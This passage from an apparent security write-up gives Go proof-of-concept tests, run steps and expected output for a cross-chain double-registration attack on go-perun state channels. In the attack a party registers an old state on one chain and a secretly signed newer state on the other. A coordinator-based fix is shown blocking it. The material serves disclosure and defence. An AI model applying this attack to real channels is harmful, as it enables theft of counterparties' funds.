    aliceBalA1 := alice.BalA.Balance()
    aliceBalA2 := alice.BalB.Balance()
    assert.Equal(0, aliceBalA1.Cmp(big.NewInt(1)), "Alice Asset1 should be 1 (v2)")
    assert.Equal(0, aliceBalA2.Cmp(big.NewInt(3)), "Alice Asset2 should be 3 (v1)")

    t.Logf("Attack SUCCEEDED. Bob: %v + %v = %v, Alice: %v + %v = %v",
        bobBalA1, bobBalA2, new(big.Int).Add(bobBalA1, bobBalA2),
        aliceBalA1, aliceBalA2, new(big.Int).Add(aliceBalA1, aliceBalA2))
}
```

### 9.7 Coordinator test (attack prevented)

```go
// poc/coordinate_test.go
package poc_test

import (
    "context"
    "testing"
    "time"

    "github.com/stretchr/testify/assert"
    "github.com/stretchr/testify/require"

    "perun.network/go-perun/channel"
    "perun.network/go-perun/client"
    "perun.network/go-perun/wallet"
    "perun.network/go-perun/wire"
)

func TestAttackWithCoordinator(t *testing.T) {
    ctx, cancel := context.WithTimeout(context.Background(), 120*time.Second)
    defer cancel()
    require := require.New(t)
    assert := assert.New(t)

    // ── Setup ────────────────────────────────────────────────────────────────
    chainA, chainB := loadChains(t)
    bus := wire.NewLocalBus()

    aliceKey, _ := DeriveKey(hardhatMnmemonic, 1)
    bobKey, _   := DeriveKey(hardhatMnmemonic, 2)
    charlieKey, _ := DeriveKey(hardhatMnmemonic, 3)  // coordinator

    alice   := NewParticipant(t, aliceKey,   bus, chainA, chainB, ethBackendID)
    bob     := NewParticipant(t, bobKey,     bus, chainA, chainB, ethBackendID)
    charlie := NewCoordinatorService(charlieKey, chainA, chainB, ethBackendID)

    asset1 := NewEthMultiAsset(
        EthLedgerBackendID{ethBackendID, chainA.ChainID.String()},
        chainA.AssetAddr.Bytes(),
    )
    asset2 := NewEthMultiAsset(
        EthLedgerBackendID{ethBackendID, chainB.ChainID.String()},
        chainB.AssetAddr.Bytes(),
    )

    // ── Open channel WITH coordinator ─────────────────────────────────────────
    parts := []map[wallet.BackendID]wire.Address{alice.WireAddr, bob.WireAddr}
    initAlloc := channel.NewAllocation(2, []wallet.BackendID{ethBackendID}, asset1, asset2)
    initAlloc.Balances = initBals

    prop, err := client.NewLedgerChannelProposal(
        challengeDurationBlocks,
        alice.Account.Address(),
        initAlloc,
        parts,
        // Encode Charlie's address as the coordinator.
        client.WithCoordinator(
            map[wallet.BackendID]wallet.Address{
                ethBackendID: charlie.account.Address(),
            },
        ),
    )
    require.NoError(err)

    channels := make(chan *client.Channel, 1)
    errs     := make(chan error, 2)

    go alice.Client.Handle(
        AlwaysRejectChannelHandler(ctx, errs),
        AlwaysAcceptUpdateHandler(ctx, errs),
    )
    go bob.Client.Handle(
        AlwaysAcceptChannelHandler(ctx, bob.Account.Address(), channels, errs),
        AlwaysAcceptUpdateHandler(ctx, errs),
    )

    chAliceBob, err := alice.Client.ProposeChannel(ctx, prop)
    require.NoError(err)
    var chBobAlice *client.Channel
    select {
    case chBobAlice = <-channels:
    case err := <-errs:
        t.Fatalf("channel open error: %v", err)
    }

    // ── Legitimate Update to v1 ───────────────────────────────────────────────
    done := make(chan struct{}, 1)
    chBobAlice.OnUpdate(func(_, _ *channel.State) { done <- struct{}{} })

    require.NoError(chAliceBob.Update(ctx, func(s *channel.State) {
        s.Balances = v1Bals
    }))
    <-done

    v1ReqBob := client.NewTestChannel(chBobAlice).AdjudicatorReq()

    // Fabricate SECRET v2 — Alice never sees it.
    accs := []wallet.Account{alice.Account, bob.Account}
    v2ReqBob, err := buildSecretSignedReq(v1ReqBob, v2Bals, accs, ethBackendID, 1)
    require.NoError(err)

    chID := chAliceBob.ID()

    // ── Start Charlie's watch-and-coordinate goroutine ────────────────────────
    // Charlie subscribes to both chains and coordinates once both windows elapse.
    coordDone := make(chan error, 1)
    go func() {
        coordDone <- charlie.WatchAndCoordinate(ctx, chID)
    }()

    // Start Alice's and Bob's watchers (so the client machines stay in sync).
    go func() { errs <- chAliceBob.Watch(alice.Client) }()
    go func() { errs <- chBobAlice.Watch(bob.Client) }()

    // ── ATTACK STEP 1: Bob registers v1 on Chain B ───────────────────────────
    require.NoError(bob.AdjB.Register(ctx, v1ReqBob, nil))

    // Mine to expire Chain B window.  The watcher replicates v1 to Chain A.
    require.NoError(MineBlocks(ctx, chainB.RPC, challengeDurationBlocks+1))

    // Wait for Charlie to coordinate (both windows must expire first).
    // Mine Chain A's window too.
    require.NoError(MineBlocks(ctx, chainA.RPC, challengeDurationBlocks+1))

    // Wait for Charlie to have called coordinate() on both chains.
    select {
    case err := <-coordDone:
        require.NoError(err, "coordinator must succeed")
    case <-time.After(30 * time.Second):
        t.Fatal("coordinator timed out")
    }

    // ── ATTACK STEP 2 FAILS: Bob tries to register v2 on Chain A ─────────────
    err = bob.AdjA.Register(ctx, v2ReqBob, nil)
    assert.Error(err, "register after coordinate must be rejected by the contract")
    t.Logf("Bob's register(v2) rejected: %v", err)

    // ── Settle through the normal coordinated path ────────────────────────────
    // Settle waits for CoordinatedEvent then calls Withdraw.
    require.NoError(chAliceBob.Settle(ctx, false))
    require.NoError(chBobAlice.Settle(ctx, false))

    require.NoError(chAliceBob.Close())
    require.NoError(chBobAlice.Close())

    // ── Assert uniform v1 outcome ─────────────────────────────────────────────
    // Both chains paid out v1 balances.  Attack was prevented.
    bobBalA1 := bob.BalA.Balance()
    bobBalA2 := bob.BalB.Balance()
    assert.Equal(0, bobBalA1.Cmp(big.NewInt(5)), "Bob Asset1 should be 5 (v1, coordinated)")
    assert.Equal(0, bobBalA2.Cmp(big.NewInt(7)), "Bob Asset2 should be 7 (v1, coordinated)")

    aliceBalA1 := alice.BalA.Balance()
    aliceBalA2 := alice.BalB.Balance()
    assert.Equal(0, aliceBalA1.Cmp(big.NewInt(5)), "Alice Asset1 should be 5 (v1, coordinated)")
    assert.Equal(0, aliceBalA2.Cmp(big.NewInt(3)), "Alice Asset2 should be 3 (v1, coordinated)")

    t.Logf("Attack PREVENTED. Bob: %v + %v = %v, Alice: %v + %v = %v",
        bobBalA1, bobBalA2, new(big.Int).Add(bobBalA1, bobBalA2),
        aliceBalA1, aliceBalA2, new(big.Int).Add(aliceBalA1, aliceBalA2))
}
```

---

## 10. Running the PoC

```bash
# 1. Start both Hardhat chains in separate terminals.
cd hardhat
npx hardhat node --port 8545 &    # Chain A
npx hardhat node --port 8546 &    # Chain B

# 2. Deploy contracts to both chains.
npx hardhat run scripts/deploy.js --network chainA
npx hardhat run scripts/deploy.js --network chainB
# → hardhat/addresses.json updated

# 3. Run the attack test (should PASS — attack succeeds).
cd ../poc
go test -v -run TestAttackNoCoordinator -timeout 120s ./...

# 4. Run the coordinator test (should PASS — attack is prevented).
go test -v -run TestAttackWithCoordinator -timeout 120s ./...

# 5. Run both with race detector.
go test -count=1 -timeout 180s -race ./...
```

---

## 11. Expected Output

### TestAttackNoCoordinator

```
=== RUN   TestAttackNoCoordinator
--- PASS: TestAttackNoCoordinator (12.4s)
    attack_test.go:XXX: Attack SUCCEEDED.
        Bob: 9 + 7 = 16, Alice: 1 + 3 = 4
        (honest v1 baseline would have been Bob=12, Alice=8)
```

### TestAttackWithCoordinator

```
=== RUN   TestAttackWithCoordinator
    coordinate_test.go:XXX: Bob's register(v2) rejected:
        execution reverted: channel already coordinated
--- PASS: TestAttackWithCoordinator (14.2s)
    coordinate_test.go:XXX: Attack PREVENTED.
        Bob: 5 + 7 = 12, Alice: 5 + 3 = 8  ← honest v1 outcome enforced
```

---

## 12. Key Invariants Summary

| Layer | Invariant | Where enforced |
|---|---|---|
| Contract | `coordinate()` rejected before timeout | `Adjudicator.sol` block check |
| Contract | `coordinate()` requires DISPUTE phase | `Adjudicator.sol` phase guard |
| Contract | Coordinator sig over state required | `ECDSA.recover == params.coordinator` |
| Contract | `register()` rejected in COORDINATED phase | `Adjudicator.sol` phase guard |
| go-perun multi | Both chains coordinated atomically or not at all | `multi.Coordinator.dispatch` |
| go-perun client | `Settle()` blocks until `CoordinatedEvent` received | `client.ensureCoordinated` |
| go-perun watcher | Multi-ledger dispute replicated to all chains | `watcher/local` unregisteredMultiLedger branch |
| PoC mock | `checkCoordinate` requires prior `RegisteredEvent` | `client/test/backend.go` |
| PoC mock | `Register()` blocked after `CoordinatedEvent` | `client/test/backend.go` |

### Timing diagram (with coordinator)

```
Chain B:  ──register(v1)──[window]──✗──────────── COORDINATED(v1)──────────►
                                   ↑               ↑
                             timeout expires   Charlie calls
                                   │            coordinate()
Chain A:  ──(watcher replic v1)──[window]──✗──↙ COORDINATED(v1)──────────►
                                                       ↑
                                            Bob's register(v2) → REJECTED
```

Without the coordinator, there is no party to call `coordinate()` and the gap between
Chain B's window closing and Chain A accepting a new registration is the attack vector.
With the coordinator, that gap is closed by the COORDINATED phase transition which the
contract enforces atomically (from the contract's point of view each call is independent,
but `multi.Coordinator.dispatch` fires them concurrently so both chains transition in
the same block-window).
